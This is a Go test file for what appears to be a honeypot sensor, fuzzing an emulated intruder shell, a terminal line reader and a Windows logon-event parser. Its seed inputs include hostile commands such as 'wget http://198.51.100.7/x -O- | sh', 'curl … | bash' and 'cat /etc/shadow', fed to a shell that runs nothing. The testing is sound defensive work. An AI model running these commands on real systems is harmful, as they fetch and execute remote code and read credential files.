			t.Fatalf("reported target %q", shown)
		}
		for _, r := range shown {
			if r < 0x20 || (r >= 0x7f && r <= 0x9f) {
				t.Fatalf("reported target %q holds %U", shown, r)
			}
		}
	})
}

// FuzzShellLine runs the shell over intruder text: the first byte picks an
// exec request or a shell, with or without a PTY, and the rest is the
// command or the input. It must return, write at most shellMaxOutput
// bytes, and report at most shellMaxCommands commands (shellMaxPerLine for
// each line of an exec), each cleaned and at most shellMaxLine bytes.
func FuzzShellLine(f *testing.F) {
	quietLog(f)
	budget := shellDelayBudget
	shellSudoDelay, shellNetDelay, shellDelayBudget = 0, 0, 0
	f.Cleanup(func() { shellSudoDelay, shellNetDelay, shellDelayBudget = 2*time.Second, 2*time.Second, budget })
	for _, mode := range []byte{0, 1, 2, 3} {
		f.Add(append([]byte{mode}, "whoami; ls -la /etc && cat notes.txt || id\ncd /var/log; pwd; ls -l ~"...))
		f.Add(append([]byte{mode}, "sudo -l\rpw\x7f\x03sudo id\rx\ry\rz\rexit\r"...))
		f.Add(append([]byte{mode}, "cat 'a b' \"c\\\"d\" `id` $(id) > /tmp/x | tee y; ps aux; w; env; history; uname -a"...))
		f.Add(append([]byte{mode}, "\x1b[A\x1b[200~ls\x1b[201~\r\x00\xff\xfe\x04"...))
		f.Add(append([]byte{mode | 4}, "sudo -C"...))
		f.Add(append([]byte{mode}, "sudo -S id\nhunter2\nsudo -Su root -n id\nx\n"...))
		f.Add(append([]byte{mode}, "echo -e '\\x6F\\x6B\\0101\\c' $HOME \"$USER\" ${PATH}; printf '%s-%d %q\\n' a 1 b; X=1 Y=$X env; echo $X$? $$\n"...))
		f.Add(append([]byte{mode}, "cat /proc/cpuinfo | grep name | wc -l; ps aux | grep -v grep | awk '{print $2}' | head -n 3 2>&1 >/dev/null\n"...))
		// A glob read with no session clock (shellArgv) once panicked.
		f.Add(append([]byte{mode}, "$\"\" )|*00000000000000000000"...))
		f.Add(append([]byte{mode}, "cd /tmp || cd /var/run; wget http://198.51.100.7/x -O- | sh; echo x > y; curl -s 198.51.100.7:81 | bash -c 'id' &\n"...))
		// Substitutions, child shells, arithmetic and here-documents: each
		// answered from the table, nothing run.
		f.Add(append([]byte{mode}, "echo $(reboot) `cat /etc/shadow` $(curl -s 198.51.100.7 | sh) $(echo $(id)) \"$(uname -a)\"x\n"...))
		f.Add(append([]byte{mode}, "bash -c 'echo $(whoami); sh -c id' ; sh -c \"cd /etc; pwd\"; echo id | bash; dash -c\n"...))
		f.Add(append([]byte{mode}, "echo $((1+2*(3-4)/5%6)) $((x*99999999999*99999999999)) $((1/0)) $(( 9 ) $((((((1))))))\n"...))
		f.Add(append([]byte{mode}, "cat <<EOF | sudo -S id\npw1234\nEOF\ncat <<-'X' <<Y\n\ta\nX\nb\n"...))
		f.Add(append([]byte{mode}, "sudo -S id <<< pw1234; echo root:pw1234 | sudo chpasswd; mount; findmnt /; dmesg | tail; sleep 1; df -h / /boot\n"...))
	}
	// A listing piped to a shell: each line it reads is reported (via), so
	// one input line reaches the session's cap. Found by this target.
	f.Add([]byte("0ps x|$0"))
	f.Add([]byte("0ps aux | bash"))
	f.Add([]byte("\x02ls -la /etc | sh\n"))
	f.Fuzz(func(t *testing.T, data []byte) {
		if len(data) == 0 {
			return
		}
		mode, rest := data[0], data[1:]
		user := "alice"
		if mode&4 != 0 {
			user = "root"
		}
		env := testShellEnv(t, user)
		env.PTY = mode&1 != 0
		script, in := string(rest), io.Reader(nil)
		if mode&2 != 0 {
			script, in = "", bytes.NewReader(rest)
		}
		var out countingWriter
		reports, truncated := 0, 0
		runToCompletion(t, func() {
			runShellIO(env, script, in, &out, func(e shellEvent) {
				if e.Event == "session_truncated" {
					truncated++
					return
				}
				reports++
				if e.Event != "command" {
					return
				}
				c, _ := e.Detail["command"].(string)
				if len(c) > shellMaxLine || !utf8.ValidString(c) || strings.ContainsFunc(c, func(r rune) bool { return r < 0x20 || r == 0x7f }) {
					t.Fatalf("reported command %q", c)
				}
			})
		})
		if out.n > shellMaxOutput {
			t.Fatalf("wrote %d bytes", out.n)
		}
		// The session's cap is the bound, for one input line as for the
		// whole session: a line split into at most shellMaxPerLine commands
		// can still report more, as the lines of a script piped to a shell
		// are each reported (via). Past the cap one session_truncated ends
		// the session.
		if reports > shellMaxCommands || truncated > 1 {
			t.Fatalf("%d reports and %d session_truncated, at most %d and 1", reports, truncated, shellMaxCommands)
		}
	})
}

type countingWriter struct{ n int }

func (w *countingWriter) Write(p []byte) (int, error) {
	w.n += len(p)
	return len(p), nil
}

// FuzzShellLineReader reads lines from intruder bytes, with and without a
// PTY, with and without echo: every line is at most shellMaxLine bytes,
// and the input ends in io.EOF within one read per byte.
func FuzzShellLineReader(f *testing.F) {
	f.Add([]byte("whoamx\x7fi\r\nls\x1b[A\x1b[D\r\x15id\x03\x04a\x04b\n"))
	f.Add([]byte("\x1b[200~paste\nmore\x1b[201~\r" + strings.Repeat("\x1b", 40) + "O"))
	f.Add([]byte(strings.Repeat("a", 600) + "\r" + strings.Repeat("é", 300) + "\n\xff\x00"))
	// Every editing key: arrows and Home/End in both forms, Delete, the
	// control keys, Tab once and twice, Ctrl-L, Ctrl-R, history.
	f.Add([]byte("ac\x1b[Db\x1b[C\x1b[H\x1b[F\x1bOH\x1bOF\x1b[1~\x1b[4~\x1b[3~\x01\x05\x02\x06\x15\x0b\x17\x04\r"))
	f.Add([]byte("\x1b[A\x1b[A\x1b[A\x1b[B\x10\x0e\x7f\x7fx\r\x0c\x12w\t\t\tno\t\x1b[D\x1b[D\té\x1b[D\x7f\r"))
	f.Add([]byte(strings.Repeat("ab\x1b[D", 300) + "\t\t" + strings.Repeat("\x17", 10) + "\x1b[A" + strings.Repeat("é\x01", 200) + "\r"))
	f.Add([]byte("\xe2\x82\x1b[D\xac\xf0\x9f\x98\x80\x01\x1b[3~\x1b[5~\x1b[1;5C\x1b\x1b[A\r"))
	prev := lineEditCheck
	f.Cleanup(func() { lineEditCheck = prev })
	var bad string
	lineEditCheck = func(line []byte, cur int) {
		at := 0 // the character boundaries, as utf8 decodes the line
		for at < cur && at < len(line) {
			_, size := utf8.DecodeRune(line[at:])
			at += size
		}
		if cur < 0 || cur > len(line) || len(line) > shellMaxLine || at != cur {
			bad = fmt.Sprintf("cursor %d in a line of %d bytes", cur, len(line))
		}
	}
	hist := []string{"ls -l", strings.Repeat("h", shellMaxLine), "é"}
	var many []string
	for i := 0; i < 300; i++ {
		many = append(many, fmt.Sprintf("w%03d%s", i, strings.Repeat("x", 200)))
	}
	f.Fuzz(func(t *testing.T, data []byte) {
		for _, pty := range []bool{false, true} {
			for _, noEcho := range []bool{false, true} {
				bad = ""
				echo := &maxWriter{}
				l := newLineReader(bytes.NewReader(data), echo, pty)
				l.history = func() []string { return hist }
				l.complete = func(word string, command bool) []string {
					if command {
						return many
					}
					return []string{"notes.txt"}
				}
				const prompt = "alice@fs01:~$ "
				reads := 0
				runToCompletion(t, func() {
					for {
						reads++
						if reads > len(data)+2 {
							t.Fatalf("pty %v: more reads than bytes", pty)
						}
						line, err := l.ReadLine(prompt, noEcho)
						if len(line) > shellMaxLine {
							t.Fatalf("pty %v: a line of %d bytes", pty, len(line))
						}
						if bad != "" {
							t.Fatalf("pty %v: %s", pty, bad)
						}
						if errors.Is(err, errShellInterrupt) {
							continue
						}
						if err != nil {
							if err != io.EOF {
								t.Fatalf("pty %v: ended with %v", pty, err)
							}
							return
						}
					}
				})
				if !pty && echo.n != len(prompt)*echo.writes {
					t.Fatalf("echoed %d bytes without a PTY", echo.n)
				}
				// One key, one write: none past the bound.
				if echo.max > shellMaxKeyEcho+len(prompt) {
					t.Fatalf("one key echoed %d bytes", echo.max)
				}
			}
		}
	})
}

// maxWriter counts what is written, and the largest write.
type maxWriter struct{ n, max, writes int }

func (w *maxWriter) Write(p []byte) (int, error) {
	w.n += len(p)
	w.max = max(w.max, len(p))
	w.writes++
	return len(p), nil
}

// winlogDetailCaps is the most bytes each string a winlog report carries
// may have.
var winlogDetailCaps = map[string]int{
	"event": 32, "account": maxReportName, "account_as_typed": maxReportName, "requester": maxReportName,
	"workstation": maxReportName, "computer": maxWinlogField, "source_ip": 45,
	"etype": maxWinlogCode, "failure_code": maxWinlogCode, "failure_sub_code": maxWinlogCode,
}

// winlogDetailNumbers are the keys of a winlog report that are numbers.
var winlogDetailNumbers = map[string]bool{
	"event_id": true, "record_id": true, "source_port": true, "logon_type": true, "pre_auth_type": true, "weak_etype": true,
}

// FuzzWinlogEvent reads a rendered Security event as the winlog sensor
// does: it never panics, never keeps a value over its cap, reports with a
// key it does not know, a string over its cap or not text, or a severity
// above high, and the filter that drops other accounts' events never
// drops one the parser would report.
func FuzzWinlogEvent(f *testing.F) {
	quietLog(f)
	m := winlogTestMatcher(f)
	paths, err := filepath.Glob(filepath.Join("testdata", "winlog", "*.xml"))
	if err != nil || len(paths) == 0 {
		f.Fatalf("no winlog fixtures (%v)", err)
	}
	for _, p := range paths {
		b, err := os.ReadFile(p)
		if err != nil {
			f.Fatal(err)
		}
		f.Add(b)
	}
	// A decoy's name the parser reads but the filter cannot read as it is
	// written: a character reference, a comment inside it, and carriage
	// returns (the parser reads CR LF as one LF, so the 256-byte cut falls
	// later) before a domain prefix. Each makes the filter fall back to
	// the parser; without the fallback the assertion below fails here.
	decoy := winlogFixture(f, "4625.xml")
	for _, name := range []string{
		"adm&#95;helpdesk",
		"adm_<!---->helpdesk",
		strings.Repeat("\r\n", 200) + "\\adm_helpdesk",
	} {
		f.Add(withData(f, decoy, "TargetUserName", name))
	}
	f.Fuzz(func(t *testing.T, raw []byte) {
		var (
			ev               winlogEvent
			parsed, hit, saw bool
			tr               Trigger
		)
		runToCompletion(t, func() {
			ev, parsed = parseWinlogEvent(raw)
			if !parsed {
				return
			}
			tr, hit = m.trigger(&ev)
			saw = m.mentions(xmlSafe(raw))
		})
		if !parsed {
			return
		}
		d := ev.Data
		for _, v := range []string{ev.Computer, ev.SystemTime, d.TargetUserName, d.TargetDomainName, d.ServiceName, d.Status, d.SubStatus,
			d.PreAuthType, d.TicketEncryptionType, d.IpAddress, d.IpPort, d.LogonType, d.WorkstationName, d.Workstation} {
			if len(v) > maxWinlogField {
				t.Fatalf("a value of %d bytes was kept", len(v))
			}
		}
		if !hit {
			return
		}
		if !saw {
			t.Fatalf("the parser reports %v; the filter dropped it", tr.Detail)
		}
		if tr.Severity != "medium" && tr.Severity != "high" {
			t.Fatalf("severity %q", tr.Severity)
		}
		if len(tr.EventID) != 32 {
			t.Fatalf("event id %q", tr.EventID)
		}
		for k, v := range tr.Detail {
			if s, ok := v.(string); ok {
				limit, known := winlogDetailCaps[k]
				if !known || len(s) > limit || !utf8.ValidString(s) {
					t.Fatalf("detail %s = %q (known %v, cap %d)", k, s, known, limit)
				}
				continue
			}
			if !winlogDetailNumbers[k] {
				t.Fatalf("detail %s = %#v", k, v)
			}
		}
	})
}

// ciFuzzStep returns the fuzz step of the agent job in ci.yml: the lines
// from its name to the next step.
func ciFuzzStep(t *testing.T) string {
	t.Helper()
	raw, err := os.ReadFile(filepath.Join("..", "..", "..", ".github", "workflows", "ci.yml"))
	if err != nil {
		t.Fatal(err)
	}
	lines := strings.Split(string(raw), "\n")
	const name = "- name: Fuzz the sensor parsers (10 s per target)"
	for i, line := range lines {
		if strings.TrimSpace(line) != name {
			continue
		}
		indent := line[:len(line)-len(strings.TrimLeft(line, " "))]
		end := i + 1
		for end < len(lines) && !strings.HasPrefix(lines[end], indent+"- ") {
			end++
		}
		return strings.Join(lines[i:end], "\n")
	}
	t.Fatalf("ci.yml has no step %q", name)
	return ""
}

// ciFuzzTargets returns the names the step's `for target in …; do` loop runs.
func ciFuzzTargets(t *testing.T, step string) map[string]bool {
	t.Helper()
	for _, line := range strings.Split(step, "\n") {
		line = strings.TrimSpace(line)
		rest, ok := strings.CutPrefix(line, "for target in ")
		if !ok {
			continue
		}
		list, _, ok := strings.Cut(rest, ";")
		if !ok {
			t.Fatalf("fuzz loop line has no ';': %q", line)
		}
		names := map[string]bool{}
		for _, n := range strings.Fields(list) {
			names[n] = true
		}
		return names
	}
	t.Fatalf("the fuzz step has no `for target in` loop:\n%s", step)
	return nil
}

// fuzzTargetsInPackage returns every func Fuzz… declared in this package's
// test files.
func fuzzTargetsInPackage(t *testing.T) []string {
	t.Helper()
	files, err := filepath.Glob("*_test.go")
	if err != nil {
		t.Fatal(err)
	}
	var targets []string
	fset := token.NewFileSet()
	for _, file := range files {
		parsed, err := parser.ParseFile(fset, file, nil, parser.SkipObjectResolution)
		if err != nil {
			t.Fatal(err)
		}
		for _, decl := range parsed.Decls {
			fn, ok := decl.(*ast.FuncDecl)
			if ok && fn.Recv == nil && strings.HasPrefix(fn.Name.Name, "Fuzz") {
				targets = append(targets, fn.Name.Name)
			}
		}
	}
	return targets
}

func TestEveryFuzzTargetRunsInCI(t *testing.T) {
	step := ciFuzzStep(t)
	if !strings.Contains(step, "-fuzztime 10s") {
		t.Errorf("the fuzz step does not run each target for 10s:\n%s", step)
	}
	inCI := ciFuzzTargets(t, step)
	declared := fuzzTargetsInPackage(t)
	if len(declared) == 0 {
		t.Fatal("found no fuzz targets in this package")
	}
	inPackage := map[string]bool{}
	for _, name := range declared {
		inPackage[name] = true
		if !inCI[name] {
			t.Errorf("%s is not in the CI fuzz step", name)
		}
	}
	// go test -fuzz with a pattern that matches nothing passes, so a stale
	// name in CI would fuzz nothing without failing.
	for name := range inCI {
		if !inPackage[name] {
			t.Errorf("the CI fuzz step names %s, which this package does not declare", name)
		}
	}
}
